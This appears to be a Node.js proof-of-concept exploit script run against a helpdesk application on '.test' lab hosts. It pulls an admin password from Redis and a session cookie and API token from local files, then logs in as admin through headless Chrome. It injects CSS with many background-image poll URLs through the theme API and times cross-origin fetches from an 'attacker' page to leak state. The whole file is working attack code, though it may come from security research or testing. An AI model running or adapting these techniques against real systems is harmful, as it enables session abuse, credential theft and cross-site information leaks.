const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
function setTheme(value) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify({ primary: value });
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject); req.end(body);
  });
}
const polls = n => `red;background-image:${Array.from({ length: n }, (_, i) => `url(/api/live/poll?timeout=2500&o=${i})`).join(',')};`;
(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.OLT_CHROME || '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });
  const attacker = await browser.newPage(); await attacker.goto(FILES + '/');
  async function round(css) {
    await setTheme(css);
    return attacker.evaluate(async helpdesk => {
      const w = window.open(helpdesk + '/settings', 'p');
      await new Promise(r => setTimeout(r, 400));
      const t0 = performance.now();
      await fetch(`${helpdesk}/api/live/poll?timeout=0&t=${Date.now()}`, { mode: 'no-cors', credentials: 'include' }).catch(() => {});
      const dt = Math.round(performance.now() - t0);
      if (w) w.close();
      return dt;
    }, HELPDESK);
  }
  const results = {};
  results.noMatch = await round('red;background-image:none;'); await new Promise(r => setTimeout(r, 1500));
  results.three = await round(polls(3)); await new Promise(r => setTimeout(r, 1500));
  results.six = await round(polls(6)); await new Promise(r => setTimeout(r, 1500));
  results.sixAgain = await round(polls(6));
  console.log(results);
  await browser.close();
})();
